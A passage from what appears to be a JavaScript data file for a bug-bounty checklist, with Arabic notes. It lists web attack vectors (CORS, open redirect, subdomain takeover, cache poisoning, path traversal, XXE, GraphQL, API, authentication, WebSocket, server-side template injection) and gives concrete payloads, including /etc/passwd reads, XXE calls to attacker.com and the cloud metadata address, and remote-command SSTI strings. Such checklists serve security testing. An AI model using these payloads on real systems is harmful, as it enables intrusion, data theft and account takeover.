{id:'cors07',name:'CORS — Credentials with Wildcard',sev:'critical',tags:['cors','credentials'],desc:'Allow-Credentials: true مع Allow-Origin: *',detail:`<ul><li>بعض الـ servers بتطبقه بشكل غلط</li><li>جرب fetch مع credentials من evil.com</li></ul>`},
{id:'cors08',name:'CORS — Leak Sensitive Data via XHR',sev:'critical',tags:['cors','data-exfil'],desc:'استغلال CORS لسرقة sensitive data',detail:`<ul><li>اعمل page بتبعت request للـ API مع credentials</li><li>اقرأ الـ response = user data, tokens, keys</li></ul>`},
{id:'cors09',name:'CORS — Intranet Services Exposed',sev:'high',tags:['cors','internal'],desc:'CORS misconfiguration على internal services',detail:`<ul><li>الـ internal apps غالباً عندها CORS مش مضبوط</li><li>جرب من external origin</li></ul>`},
{id:'cors10',name:'CORS — Pre-flight Cache Poisoning',sev:'high',tags:['cors','cache'],desc:'تسميم الـ CORS pre-flight cache',detail:`<ul><li>الـ browser بيخزن الـ pre-flight responses</li><li>ممكن تتلاعب بالـ cached CORS policy</li></ul>`}
]}
,{id:'redirect',title:'Open Redirect — All Vectors',icon:'↪️',color:'#0f766e',items:[
{id:'rd01',name:'Open Redirect — Basic URL Parameter',sev:'medium',tags:['open-redirect'],desc:'redirect parameter بيوجه لأي URL',detail:`<ul><li>دور على: <code>redirect=</code>, <code>next=</code>, <code>url=</code>, <code>return=</code></li><li>جرب: <code>?redirect=https://evil.com</code></li></ul>`},
{id:'rd02',name:'Open Redirect — Double Slash',sev:'medium',tags:['open-redirect','bypass'],desc:'تجاوز الـ validation بـ double slash',detail:`<ul><li>جرب: <code>?next=//evil.com</code></li><li>جرب: <code>?next=///evil.com</code></li></ul>`},
{id:'rd03',name:'Open Redirect — Backslash Bypass',sev:'medium',tags:['open-redirect','bypass'],desc:'استخدام backslash لتجاوز الـ validation',detail:`<ul><li>جرب: <code>?url=/\evil.com</code></li><li>جرب: <code>?url=https:\/\/evil.com</code></li></ul>`},
{id:'rd04',name:'Open Redirect — @-sign Bypass',sev:'high',tags:['open-redirect','bypass'],desc:'استخدام @ في URL لتجاوز domain check',detail:`<ul><li>جرب: <code>?url=https://target.com@evil.com</code></li><li>البراوزر بيعتبر target.com credentials والـ host هو evil.com</li></ul>`},
{id:'rd05',name:'Open Redirect — Fragment Bypass',sev:'medium',tags:['open-redirect','bypass'],desc:'استخدام # في URL',detail:`<ul><li>جرب: <code>?url=https://evil.com#target.com</code></li><li>الـ validation ممكن يشوف target.com بس البراوزر يروح evil.com</li></ul>`},
{id:'rd06',name:'Open Redirect → OAuth Token Theft',sev:'critical',tags:['open-redirect','oauth','ato'],desc:'Open redirect في نفس الـ domain = OAuth token theft',detail:`<ul><li>استخدمه في redirect_uri للـ OAuth</li><li>الـ provider بيقبله لأنه في نفس الـ domain</li></ul>`},
{id:'rd07',name:'Open Redirect → Phishing',sev:'high',tags:['open-redirect','phishing'],desc:'Open redirect لصفحة phishing مشابهة',detail:`<ul><li>أنشئ صفحة login مشابهة للـ target</li><li>ابعت الـ victim: <code>target.com/redirect?url=evil.com/login</code></li></ul>`},
{id:'rd08',name:'Open Redirect — JavaScript URL',sev:'high',tags:['open-redirect','xss'],desc:'استخدام javascript: URL في الـ redirect',detail:`<ul><li>جرب: <code>?url=javascript:alert(1)</code></li><li>جرب: <code>?url=data:text/html,&lt;script&gt;alert(1)&lt;/script&gt;</code></li></ul>`},
{id:'rd09',name:'Open Redirect — URL Encoding Bypass',sev:'medium',tags:['open-redirect','bypass'],desc:'تجاوز الـ validation بـ URL encoding',detail:`<ul><li>جرب: <code>?url=%68%74%74%70%73%3A%2F%2Fevil.com</code></li><li>جرب double encoding</li></ul>`},
{id:'rd10',name:'Open Redirect in Logout Endpoint',sev:'high',tags:['open-redirect','logout'],desc:'الـ post-logout redirect مش بيتتحقق منه',detail:`<ul><li><code>/logout?redirect=https://evil.com</code></li><li>الـ user بيتحول لـ evil.com بعد logout</li></ul>`},
{id:'rd11',name:'Open Redirect — Header-based',sev:'medium',tags:['open-redirect','headers'],desc:'الـ redirect بييجي من headers مش URL params',detail:`<ul><li>شوف: Referer-based redirects</li><li>شوف: X-Forwarded-Host-based redirects</li></ul>`},
{id:'rd12',name:'Open Redirect → SSRF Chain',sev:'high',tags:['open-redirect','ssrf'],desc:'Open redirect يُستخدم كـ SSRF bypass',detail:`<ul><li>ابعت SSRF request للـ open redirect endpoint</li><li>الـ server بيتبع الـ redirect لـ internal IP</li></ul>`}
]}
,{id:'subdomain',title:'Subdomain Takeover',icon:'🌐',color:'#7c3aed',items:[
{id:'sub01',name:'Takeover — GitHub Pages',sev:'high',tags:['subdomain','takeover'],desc:'Subdomain CNAME لـ GitHub Pages مش مطالب بيه',detail:`<ul><li>CNAME → username.github.io</li><li>انشئ GitHub repo بنفس الاسم</li><li>خذ control على الـ subdomain</li></ul>`},
{id:'sub02',name:'Takeover — Heroku',sev:'high',tags:['subdomain','takeover'],desc:'Subdomain CNAME لـ Heroku app محذوف',detail:`<ul><li>CNAME → app.herokuapp.com</li><li>انشئ Heroku app بنفس الاسم</li></ul>`},
{id:'sub03',name:'Takeover — AWS S3',sev:'critical',tags:['subdomain','takeover','aws'],desc:'Subdomain CNAME لـ S3 bucket مش موجود',detail:`<ul><li>CNAME → bucket.s3.amazonaws.com</li><li>انشئ الـ bucket وخذ control</li></ul>`},
{id:'sub04',name:'Takeover — Azure',sev:'high',tags:['subdomain','takeover','azure'],desc:'Subdomain CNAME لـ Azure service محذوفة',detail:`<ul><li>CNAME → *.azurewebsites.net</li><li>انشئ Azure app بنفس الاسم</li></ul>`},
{id:'sub05',name:'Takeover — Netlify',sev:'high',tags:['subdomain','takeover'],desc:'Subdomain CNAME لـ Netlify site محذوف',detail:`<ul><li>CNAME → *.netlify.app</li><li>claim الـ subdomain في Netlify</li></ul>`},
{id:'sub06',name:'Takeover — Fastly',sev:'high',tags:['subdomain','takeover'],desc:'Subdomain CNAME لـ Fastly service',detail:`<ul><li>CNAME → *.fastly.net</li><li>register الـ subdomain في Fastly</li></ul>`},
{id:'sub07',name:'Takeover — SendGrid',sev:'high',tags:['subdomain','takeover'],desc:'Subdomain CNAME لـ SendGrid',detail:`<ul><li>CNAME → sendgrid.net domains</li><li>استغل للـ phishing emails من الـ domain</li></ul>`},
{id:'sub08',name:'Takeover — Zendesk',sev:'medium',tags:['subdomain','takeover'],desc:'Subdomain CNAME لـ Zendesk account محذوف',detail:`<ul><li>CNAME → *.zendesk.com</li><li>انشئ Zendesk account وclaim الـ subdomain</li></ul>`},
{id:'sub09',name:'Takeover → ATO via Cookie',sev:'critical',tags:['subdomain','takeover','ato'],desc:'Subdomain takeover = سرقة session cookies',detail:`<ul><li>خذ control على sub.target.com</li><li>Cookie بـ domain=.target.com = sub بيشوفه</li><li>اعمل page تسرق الـ cookies</li></ul>`},
{id:'sub10',name:'Takeover → OAuth redirect_uri',sev:'critical',tags:['subdomain','takeover','oauth'],desc:'Subdomain takeover = valid OAuth redirect_uri',detail:`<ul><li>sub.target.com تحت سيطرتك</li><li>استخدمه في redirect_uri للـ OAuth</li></ul>`},
{id:'sub11',name:'NS Takeover — Dangling NS Records',sev:'critical',tags:['subdomain','takeover','dns'],desc:'NS records بتشاور على DNS server مش مسجل',detail:`<ul><li>دور على NS records للـ subdomains</li><li>لو الـ NS domain مش مسجل = انشئه وتحكم في الـ DNS</li></ul>`},
{id:'sub12',name:'Wildcard Subdomain — Unauthenticated Access',sev:'high',tags:['subdomain','wildcard'],desc:'Wildcard subdomain بيعمل route لـ unauthenticated service',detail:`<ul><li>جرب: anything.target.com</li><li>لو بيرد = wildcard configured</li><li>دور على الـ service المحددة</li></ul>`}
]}
,{id:'webcache',title:'Web Cache Attacks',icon:'🗄️',color:'#b45309',items:[
{id:'wc01',name:'Cache Poisoning — X-Forwarded-Host',sev:'critical',tags:['cache','poison'],desc:'تسميم الـ cache بـ X-Forwarded-Host header',detail:`<ul><li>ابعت: <code>X-Forwarded-Host: evil.com</code></li><li>لو الـ response بيعكسه + X-Cache: HIT = vulnerable</li><li>كل user بييجي بعدك بيحصل على الـ poisoned response</li></ul>`},
{id:'wc02',name:'Cache Poisoning — X-Forwarded-Scheme',sev:'high',tags:['cache','poison'],desc:'تسميم الـ cache بـ X-Forwarded-Scheme',detail:`<ul><li>ابعت: <code>X-Forwarded-Scheme: http</code></li><li>الـ app ممكن يولد HTTP links بدل HTTPS</li></ul>`},
{id:'wc03',name:'Cache Poisoning — Unkeyed Query Parameter',sev:'high',tags:['cache','poison'],desc:'تسميم الـ cache بـ query parameter مش في الـ cache key',detail:`<ul><li>استخدم Param Miner لاكتشاف unkeyed params</li><li>حط XSS payload في الـ param</li></ul>`},
{id:'wc04',name:'Cache Poisoning — Fat GET Request',sev:'high',tags:['cache','poison'],desc:'إضافة body في GET request لـ cache poisoning',detail:`<ul><li>ابعت GET request مع body</li><li>بعض الـ servers بيعالج الـ body بس مش في الـ cache key</li></ul>`},
{id:'wc05',name:'Cache Deception — Trick Cache to Store User Data',sev:'high',tags:['cache','deception'],desc:'خداع الـ cache لتخزين sensitive user data',detail:`<ul><li>الـ cache بيخزن /profile/settings.css اللي هو /profile/settings</li><li>ابعت رابط للـ victim: target.com/profile.css</li><li>شوف الـ cached response</li></ul>`},
{id:'wc06',name:'Cache Poisoning — HTTP Request Smuggling',sev:'critical',tags:['cache','smuggling'],desc:'استخدام request smuggling لتسميم الـ cache',detail:`<ul><li>Smuggle request بـ XSS payload</li><li>الـ cache بيخزن الـ poisoned response</li></ul>`},
{id:'wc07',name:'Cache Poisoning — Host Header in Reset Link',sev:'critical',tags:['cache','password-reset','host-header'],desc:'Host header poisoning + cache = mass reset link hijack',detail:`<ul><li>الـ reset link بيتخزن في cache مع attacker domain</li><li>كل user بيطلب reset بيحصل على link للـ attacker</li></ul>`},
{id:'wc08',name:'Cache Key Normalization Bypass',sev:'medium',tags:['cache','bypass'],desc:'الـ cache key normalization بيتيح cache poisoning',detail:`<ul><li>جرب: target.com/page%2F vs target.com/page/</li><li>الـ cache ممكن يعتبرهم نفس الـ key</li></ul>`},
{id:'wc09',name:'Cache Poisoning via UTF-8 Encoding',sev:'medium',tags:['cache','bypass','unicode'],desc:'استخدام Unicode في URL لـ cache bypass',detail:`<ul><li>الـ cache بيخزن /admin%E2%80%8B بنفس key /admin</li><li>ممكن تصل لـ pages محمية</li></ul>`}]}
,{id:'pathtraversal',title:'Path Traversal Attacks',icon:'📂',color:'#dc2626',items:[
{id:'pt01',name:'Classic Path Traversal — File Read',sev:'critical',tags:['path-traversal','lfi'],desc:'قراءة ملفات من السيرفر',detail:`<ul><li>جرب: <code>?file=../../../etc/passwd</code></li><li>جرب: <code>?path=../../../../windows/win.ini</code></li><li>استهدف: /etc/passwd, /etc/shadow, config files</li></ul>`},
{id:'pt02',name:'Path Traversal — URL Encoded',sev:'high',tags:['path-traversal','bypass'],desc:'تجاوز الـ filter بـ URL encoding',detail:`<ul><li>جرب: <code>%2e%2e%2f</code> بدل <code>../</code></li><li>جرب double encoding: <code>%252e%252e%252f</code></li><li>جرب: <code>..%c0%af</code></li></ul>`},
{id:'pt03',name:'Path Traversal — Null Byte',sev:'high',tags:['path-traversal','bypass'],desc:'استخدام null byte لتجاوز الـ extension check',detail:`<ul><li>جرب: <code>?file=../../../etc/passwd%00.txt</code></li><li>الـ null byte بيقطع الـ string في C-based languages</li></ul>`},
{id:'pt04',name:'Path Traversal — Bypass via Absolute Path',sev:'high',tags:['path-traversal','bypass'],desc:'استخدام absolute path بدل relative',detail:`<ul><li>جرب: <code>?file=/etc/passwd</code></li><li>جرب: <code>?file=file:///etc/passwd</code></li></ul>`},
{id:'pt05',name:'Path Traversal in ZIP/Archive Extraction',sev:'critical',tags:['path-traversal','zip-slip'],desc:'Zip Slip attack',detail:`<ul><li>ضع في الـ zip: <code>../../webroot/shell.php</code></li><li>يحصل عند extract بدون validation</li></ul>`},
{id:'pt06',name:'Path Traversal in File Download',sev:'critical',tags:['path-traversal','file-download'],desc:'LFI في download endpoint',detail:`<ul><li><code>GET /download?file=report.pdf</code></li><li>غير لـ: <code>?file=../../../etc/passwd</code></li></ul>`},
{id:'pt07',name:'Path Traversal — Windows-specific',sev:'high',tags:['path-traversal','windows'],desc:'Path traversal على Windows servers',detail:`<ul><li>جرب: <code>..\..\..\windows\win.ini</code></li><li>جرب: <code>..%5c..%5c..%5c</code></li></ul>`},
{id:'pt08',name:'Path Traversal → LFI → RCE via Log Poisoning',sev:'critical',tags:['path-traversal','lfi','rce'],desc:'LFI + log poisoning = RCE',detail:`<ul><li>اكتب PHP code في الـ user-agent header</li><li>اقرأ الـ access log بـ LFI</li><li>LFI بيتنفذ الـ PHP code</li></ul>`},
{id:'pt09',name:'Path Traversal — Bypass Repeated Chars',sev:'medium',tags:['path-traversal','bypass'],desc:'تجاوز الـ filter بتكرار الـ chars',detail:`<ul><li>جرب: <code>....//....//etc/passwd</code></li><li>الـ filter بيشيل ../ مرة واحدة بيفضل ../</li></ul>`},
{id:'pt10',name:'Path Traversal in Image Processing',sev:'high',tags:['path-traversal','image'],desc:'Path traversal في endpoints بتعالج images',detail:`<ul><li><code>GET /resize?image=photo.jpg</code></li><li>غير لـ: <code>?image=../../../etc/passwd</code></li></ul>`}
]}
,{id:'xml',title:'XML & XXE Attacks',icon:'📋',color:'#7e22ce',items:[
{id:'xml01',name:'XXE — Classic File Read',sev:'critical',tags:['xxe','lfi'],desc:'قراءة ملفات من السيرفر عبر XXE',detail:`<ul><li><code>&lt;!DOCTYPE foo [&lt;!ENTITY xxe SYSTEM "file:///etc/passwd"&gt;]&gt;</code></li><li>استخدم <code>&amp;xxe;</code> في الـ XML content</li></ul>`},
{id:'xml02',name:'XXE — SSRF via HTTP',sev:'critical',tags:['xxe','ssrf'],desc:'XXE للـ SSRF',detail:`<ul><li><code>&lt;!ENTITY xxe SYSTEM "http://169.254.169.254/"&gt;</code></li><li>استخدم للوصول لـ AWS/GCP metadata</li></ul>`},
{id:'xml03',name:'XXE — Blind OOB via DNS',sev:'high',tags:['xxe','blind','oob'],desc:'Blind XXE عبر DNS lookup',detail:`<ul><li><code>&lt;!ENTITY xxe SYSTEM "http://xyz.attacker.com/"&gt;</code></li><li>استخدم interactsh للـ confirmation</li></ul>`},
{id:'xml04',name:'XXE — via SVG Upload',sev:'critical',tags:['xxe','svg'],desc:'XXE في SVG files',detail:`<ul><li>SVG يدعم XML → حقن XXE في الـ SVG</li></ul>`},
{id:'xml05',name:'XXE — via DOCX/XLSX Upload',sev:'critical',tags:['xxe','docx'],desc:'XXE في Office documents',detail:`<ul><li>DOCX = ZIP بيحتوي على XML files</li><li>حقن XXE في word/document.xml</li></ul>`},
{id:'xml06',name:'XXE — via SOAP Endpoints',sev:'critical',tags:['xxe','soap'],desc:'XXE في SOAP web services',detail:`<ul><li>SOAP بيستخدم XML</li><li>حقن XXE في الـ SOAP body</li></ul>`},
{id:'xml07',name:'XXE — Parameter Entity Bypass',sev:'high',tags:['xxe','bypass'],desc:'تجاوز XXE filters بـ parameter entities',detail:`<ul><li>استخدم parameter entities: <code>%xxe;</code></li><li>مفيدة لـ blind XXE</li></ul>`},
{id:'xml08',name:'XXE — via PDF Parser',sev:'critical',tags:['xxe','pdf'],desc:'XXE في PDF generation/parsing',detail:`<ul><li>بعض الـ PDF parsers بتعالج XML</li><li>حقن XXE في الـ PDF content</li></ul>`},
{id:'xml09',name:'XInclude Attack',sev:'high',tags:['xxe','xinclude'],desc:'استخدام XInclude بدل DOCTYPE لـ XXE',detail:`<ul><li><code>&lt;foo xmlns:xi="http://www.w3.org/2001/XInclude"&gt;&lt;xi:include parse="text" href="file:///etc/passwd"/&gt;&lt;/foo&gt;</code></li><li>يعمل لو الـ DOCTYPE مبلوك</li></ul>`},
{id:'xml10',name:'XXE via RSS/Atom Feed',sev:'high',tags:['xxe','rss'],desc:'XXE في RSS/Atom feed parsing',detail:`<ul><li>لو الـ app بيعمل parse لـ external RSS feeds</li><li>حقن XXE في الـ feed</li></ul>`}
]}
,{id:'graphql',title:'GraphQL Attacks — Deep Dive',icon:'⬡',color:'#e11d48',items:[
{id:'gql02',name:'GraphQL — Unauthorized Mutation',sev:'critical',tags:['graphql','privesc'],desc:'Mutations بدون authorization check',detail:`<ul><li>دور على: updateUserRole, verifyAccount, deleteUser</li><li>نفذها كـ regular user</li></ul>`},
{id:'gql03',name:'GraphQL — Batching Attack for Rate Limit Bypass',sev:'high',tags:['graphql','rate-limit'],desc:'إرسال 1000 queries في request واحد',detail:`<ul><li><code>[{"query":"..."},{"query":"..."}]</code></li><li>استخدم لـ brute force passwords أو OTPs</li></ul>`},
{id:'gql04',name:'GraphQL — IDOR via Node ID',sev:'high',tags:['graphql','idor'],desc:'الـ node IDs في GraphQL قابلة للـ enumeration',detail:`<ul><li>غير الـ node ID في الـ query</li><li><code>node(id: "VXNlcjox") { ... }</code></li></ul>`},
,
{id:'gql07',name:'GraphQL — Alias Overloading',sev:'high',tags:['graphql','bypass'],desc:'استخدام aliases لتجاوز rate limiting',detail:`<ul><li><code>{ a: login(user:"x",pass:"a") b: login(user:"x",pass:"b") }</code></li><li>كل request = 1 HTTP call بس أكتر من operation</li></ul>`},
{id:'gql08',name:'GraphQL — CSRF via GET Request',sev:'high',tags:['graphql','csrf'],desc:'GraphQL mutations ممكن تتنفذ via GET',detail:`<ul><li>بعض الـ servers بيقبلوا mutations في GET</li><li><code>GET /graphql?query=mutation{deleteAccount}</code></li></ul>`},
{id:'gql10',name:'GraphQL — Stored XSS via Mutation',sev:'high',tags:['graphql','xss'],desc:'حقن XSS payload عبر GraphQL mutation',detail:`<ul><li><code>mutation { updateProfile(bio: "&lt;script&gt;alert(1)&lt;/script&gt;") }</code></li></ul>`},
{id:'gql11',name:'GraphQL — Authorization Bypass via Alias',sev:'critical',tags:['graphql','bac'],desc:'استخدام aliases للوصول لـ protected fields',detail:`<ul><li>بعض الـ resolvers بيتحقق من الـ field name مش الـ resolver</li><li>جرب: <code>{ x: adminUsers { id email } }</code></li></ul>`},
{id:'gql12',name:'GraphQL — Subscription Abuse',sev:'high',tags:['graphql','websocket'],desc:'استغلال GraphQL subscriptions للوصول لـ real-time data',detail:`<ul><li>subscriptions بيستخدموا WebSocket</li><li>جرب الاشتراك في events مش مصرح بيها</li></ul>`}
]}
,{id:'api',title:'API Security — All Vectors',icon:'🔌',color:'#0891b2',items:[
{id:'api01',name:'API — Broken Object Level Authorization',sev:'critical',tags:['api','bola','idor'],desc:'BOLA: الـ API مش بتتحقق من object ownership',detail:`<ul><li><code>GET /api/orders/12345</code> → غير 12345</li><li>جرب كل الـ resource types</li></ul>`},
{id:'api02',name:'API — Excessive Data Exposure',sev:'high',tags:['api','over-exposure'],desc:'الـ API بترجع أكتر من اللي المفروض',detail:`<ul><li>قارن الـ API response بالـ UI</li><li>دور على: password_hash, ssn, credit_card, admin_flag</li></ul>`},
{id:'api03',name:'API — Mass Assignment',sev:'high',tags:['api','mass-assignment'],desc:'إضافة fields غير متوقعة في الـ request',detail:`<ul><li>حلل الـ API response → ابعت نفس الـ fields في PUT/PATCH</li><li>جرب: role, admin, verified, balance</li></ul>`},
{id:'api04',name:'API — Lack of Rate Limiting',sev:'medium',tags:['api','rate-limit'],desc:'مفيش rate limiting على sensitive endpoints',detail:`<ul><li>جرب: login, forgot password, OTP verification</li><li>ابعت 200 request وشوف لو في block</li></ul>`},
{id:'api05',name:'API — Broken Function Level Authorization',sev:'critical',tags:['api','bfla'],desc:'Functions محمية على الـ UI بس مش على الـ API',detail:`<ul><li>جرب: /api/admin/users, /api/export-all, /api/delete/other</li></ul>`},
{id:'api06',name:'API — Improper Assets Management',sev:'high',tags:['api','versioning'],desc:'API versions قديمة لسه شغالة بدون security',detail:`<ul><li>جرب: /api/v1/, /api/v2/, /api/beta/</li></ul>`},
{id:'api07',name:'API — Security Misconfiguration',sev:'high',tags:['api','misconfiguration'],desc:'APIs بدون proper security headers',detail:`<ul><li>شوف: CORS, CSP, X-Frame-Options headers</li><li>شوف: debug mode, verbose errors, stack traces</li></ul>`},
{id:'api08',name:'API Key in URL Parameter',sev:'high',tags:['api','api-key'],desc:'الـ API key في URL = بيتسجل في logs',detail:`<ul><li><code>GET /api/data?key=abc123</code></li><li>الـ key في URL بيظهر في: server logs, browser history, referrer</li></ul>`},
{id:'api09',name:'API — Insecure Direct Object Reference in Headers',sev:'critical',tags:['api','idor','headers'],desc:'الـ API بتقبل user ID من headers',detail:`<ul><li>جرب: <code>X-User-ID: 1</code></li><li>جرب: <code>X-Forwarded-User: admin</code></li></ul>`},
{id:'api10',name:'API — Unrestricted Resource Consumption',sev:'high',tags:['api','dos'],desc:'مفيش limits على الـ resource consumption',detail:`<ul><li>جرب: طلب files ضخمة</li><li>جرب: long running operations</li><li>جرب: nested queries عميقة</li></ul>`},
{id:'api12',name:'REST API — HTTP Verb Tampering',sev:'high',tags:['api','method'],desc:'تغيير HTTP method للوصول لـ functions مختلفة',detail:`<ul><li>جرب PATCH بدل PUT</li><li>جرب OPTIONS للحصول على allowed methods</li><li>جرب TRACE, CONNECT</li></ul>`},
{id:'api13',name:'API — Shadow Parameters via Param Miner',sev:'high',tags:['api','params'],desc:'اكتشاف parameters مخفية',detail:`<ul><li>استخدم Param Miner (Burp)</li><li>جرب: ?debug=true, ?internal=1, ?admin=true</li></ul>`},
{id:'api14',name:'API — JWT in Query Parameter',sev:'high',tags:['api','jwt'],desc:'الـ JWT في URL parameter بدل Authorization header',detail:`<ul><li><code>GET /api/data?token=eyJ...</code></li><li>الـ JWT في URL = logs exposure</li></ul>`},
{id:'api15',name:'API — Lack of Input Validation',sev:'high',tags:['api','input-validation'],desc:'مفيش input validation على الـ API',detail:`<ul><li>ابعت: negative numbers, very long strings, special chars</li><li>جرب: null, undefined, [], {}, arrays بدل strings</li></ul>`},
{id:'api16',name:'API — Server-Side Request Forgery via Import',sev:'critical',tags:['api','ssrf'],desc:'Import/fetch endpoints = SSRF',detail:`<ul><li><code>POST /api/import {"url":"http://evil.com"}</code></li><li>جرب: internal IPs, metadata URLs</li></ul>`},
{id:'api17',name:'API — Lack of Object-Level Authorization in Arrays',sev:'high',tags:['api','idor'],desc:'الـ API مش بتتحقق من كل item في array',detail:`<ul><li>في bulk operations: حط IDs مختلطة من users تانيين</li></ul>`},
{id:'api18',name:'API — Bypassing Business Rules via API',sev:'critical',tags:['api','business-logic'],desc:'Business rules في الـ frontend بس مش في الـ API',detail:`<ul><li>ادفع أقل من الـ minimum</li><li>اشتري أكتر من الـ maximum allowed</li></ul>`}
]}
,{id:'auth',title:'Authentication Attacks',icon:'🔒',color:'#be123c',items:[
{id:'auth01',name:'Brute Force — Login with No Rate Limit',sev:'high',tags:['auth','brute-force'],desc:'مفيش rate limit على الـ login',detail:`<ul><li>استخدم Burp Intruder مع password list</li><li>دور على: lockout mechanism</li></ul>`},
{id:'auth02',name:'Credential Stuffing',sev:'high',tags:['auth','credential-stuffing'],desc:'استخدام leaked credentials من breaches',detail:`<ul><li>استخدم databases زي Have I Been Pwned</li><li>جرب credentials من breaches معروفة</li></ul>`},
{id:'auth03',name:'Default Credentials',sev:'critical',tags:['auth','default-creds'],desc:'الـ app بيستخدم default credentials',detail:`<ul><li>جرب: admin/admin, admin/password, admin/123456</li><li>جرب: root/root, guest/guest</li></ul>`},
,
{id:'auth06',name:'Password Policy Bypass',sev:'high',tags:['auth','password'],desc:'تجاوز الـ password policy',detail:`<ul><li>الـ policy في الـ frontend بس؟</li><li>جرب ابعت weak password مباشرة للـ API</li></ul>`},
{id:'auth07',name:'HTTP Basic Auth — Weak Credentials',sev:'high',tags:['auth','basic-auth'],desc:'HTTP Basic Auth بـ credentials ضعيفة',detail:`<ul><li>شوف الـ WWW-Authenticate header</li><li>جرب: admin/admin, test/test</li></ul>`},
{id:'auth08',name:'Multi-Step Auth Bypass',sev:'critical',tags:['auth','logic-flaw'],desc:'تجاوز multi-step authentication',detail:`<ul><li>ابعت request الـ step الأخير مباشرة</li><li>هل الـ server بيتحقق من إتمام كل الـ steps؟</li></ul>`},
{id:'auth09',name:'Authentication Bypass via Parameter Injection',sev:'critical',tags:['auth','injection'],desc:'حقن parameters لتجاوز الـ authentication',detail:`<ul><li>جرب: <code>?admin=true</code></li><li>جرب: <code>?authenticated=true</code></li><li>جرب: <code>?role=admin</code></li></ul>`},
{id:'auth10',name:'Weak Password Reset Question',sev:'high',tags:['auth','security-question'],desc:'Security questions بإجابات قابلة للتخمين',detail:`<ul><li>What is your mother's maiden name?</li><li>What city were you born in?</li></ul>`},
{id:'auth11',name:'Authentication via Cookie Tampering',sev:'critical',tags:['auth','cookie'],desc:'الـ authentication state في cookie قابلة للتعديل',detail:`<ul><li>شوف: <code>isLoggedIn=false</code></li><li>غير لـ: <code>isLoggedIn=true</code></li></ul>`},
{id:'auth12',name:'Pre-auth Race Condition',sev:'high',tags:['auth','race-condition'],desc:'Race condition قبل اكتمال الـ authentication',detail:`<ul><li>ابعت requests في parallel أثناء الـ authentication</li><li>ممكن تحصل على partial auth state</li></ul>`},
{id:'auth13',name:'Authentication Token Replay Attack',sev:'high',tags:['auth','replay'],desc:'إعادة استخدام authentication tokens',detail:`<ul><li>احتفظ بـ token قديم</li><li>استخدمه بعد فترة</li></ul>`},
{id:'auth14',name:'Insecure Remember Me Implementation',sev:'high',tags:['auth','remember-me'],desc:'الـ remember me functionality مش آمنة',detail:`<ul><li>تحقق من الـ remember me token format</li><li>هل هو predictable؟ هل قابل للـ brute force؟</li></ul>`}
]}
,{id:'websocket',title:'WebSocket Attacks',icon:'🔄',color:'#0e7490',items:[
{id:'ws01',name:'WebSocket — No Auth Check on Messages',sev:'high',tags:['websocket','bac'],desc:'الـ WebSocket messages بدون authorization',detail:`<ul><li>افتح الـ WebSocket في Burp</li><li>غير الـ user IDs في الـ messages</li></ul>`},
{id:'ws02',name:'WebSocket — Cross-Site WebSocket Hijacking',sev:'critical',tags:['websocket','csrf'],desc:'إنشاء WebSocket connection من evil.com',detail:`<ul><li>WebSocket upgrade requests لا تخضع لـ SOP</li><li>اعمل page تفتح WebSocket connection للـ target</li><li>لو مفيش CSRF check = تقدر تقرأ/تكتب messages</li></ul>`},
{id:'ws03',name:'WebSocket — Message Injection',sev:'high',tags:['websocket','injection'],desc:'حقن messages خبيثة في الـ WebSocket',detail:`<ul><li>افتح connection عادي</li><li>ابعت messages بـ payloads مختلفة</li></ul>`},
{id:'ws04',name:'WebSocket — Upgrade Header Injection',sev:'high',tags:['websocket','headers'],desc:'حقن headers في الـ WebSocket upgrade request',detail:`<ul><li>الـ upgrade request هو HTTP request عادي</li><li>جرب حقن headers في الـ upgrade</li></ul>`},
{id:'ws06',name:'WebSocket — Stored XSS via Message',sev:'high',tags:['websocket','xss'],desc:'حقن XSS payload في WebSocket message',detail:`<ul><li>WebSocket message بيتعرض في الـ UI بدون encoding</li><li>ابعت: <code>&lt;img src=x onerror=alert(1)&gt;</code></li></ul>`},
{id:'ws07',name:'WebSocket — IDOR via Channel/Room ID',sev:'high',tags:['websocket','idor'],desc:'الوصول لـ channels/rooms مش بتاعتك',detail:`<ul><li>غير الـ room_id أو channel_id في الـ messages</li><li>انضم لـ private rooms</li></ul>`},
{id:'ws08',name:'WebSocket — Weak Ticket Authentication',sev:'high',tags:['websocket','auth'],desc:'الـ WebSocket ticket ضعيف أو قابل للـ forging',detail:`<ul><li>شوف الـ ticket في الـ upgrade URL</li><li>حلل الـ ticket structure وحاول تزوره</li></ul>`}
]}
,{id:'serverside',title:'Server-Side Vulnerabilities',icon:'🖥️',color:'#7c3aed',items:[
{id:'ss_01',name:'Server-Side Template Injection — Jinja2',sev:'critical',tags:['ssti','python','rce'],desc:'Jinja2 SSTI → RCE',detail:`<ul><li><code>{{config.__class__.__init__.__globals__['os'].popen('id').read()}}</code></li><li>استخدم tplmap للـ auto exploitation</li></ul>`},
{id:'ss_02',name:'Server-Side Template Injection — Twig',sev:'critical',tags:['ssti','php','rce'],desc:'Twig SSTI → RCE',detail:`<ul><li><code>{{_self.env.registerUndefinedFilterCallback("exec")}}</code></li></ul>`},
{id:'ss_03',name:'Server-Side Template Injection — FreeMarker',sev:'critical',tags:['ssti','java','rce'],desc:'FreeMarker SSTI → RCE',detail:`<ul><li><code>&#36;{"freemarker.template.utility.Execute"?new()("id")}</code></li></ul>`},
{id:'ss_04',name:'Server-Side Template Injection — Velocity',sev:'critical',tags:['ssti','java','rce'],desc:'Velocity SSTI → RCE',detail:`<ul><li><code>#set($e="e");$e.getClass().forName("java.lang.Runtime").getMethod("exec","a".getClass()).invoke($e.getClass().forName("java.lang.Runtime").getMethod("getRuntime").invoke(null),"id")</code></li></ul>`},
{id:'ss_05',name:'Server-Side Include Injection',sev:'high',tags:['ssi','injection'],desc:'حقن Server-Side Includes في الـ content',detail:`<ul><li>جرب: <code>&lt;!--#exec cmd="id" --&gt;</code></li><li>جرب: <code>&lt;!--#include file="/etc/passwd" --&gt;</code></li></ul>`},
{id:'ss_06',name:'Expression Language Injection',sev:'critical',tags:['el','injection','rce'],desc:'حقن EL في Java apps',detail:`<ul><li>جرب: <code>&#36;{7*7}</code></li><li>جرب: <code>#{7*7}</code> (Spring)</li></ul>`},
{id:'ss_07',name:'Object Injection — PHP',sev:'critical',tags:['deserialization','php','rce'],desc:'PHP object injection',detail:`<ul><li>جرب حقن serialized PHP object في cookies أو parameters</li><li>استخدم phpggc لـ gadget chains</li></ul>`},
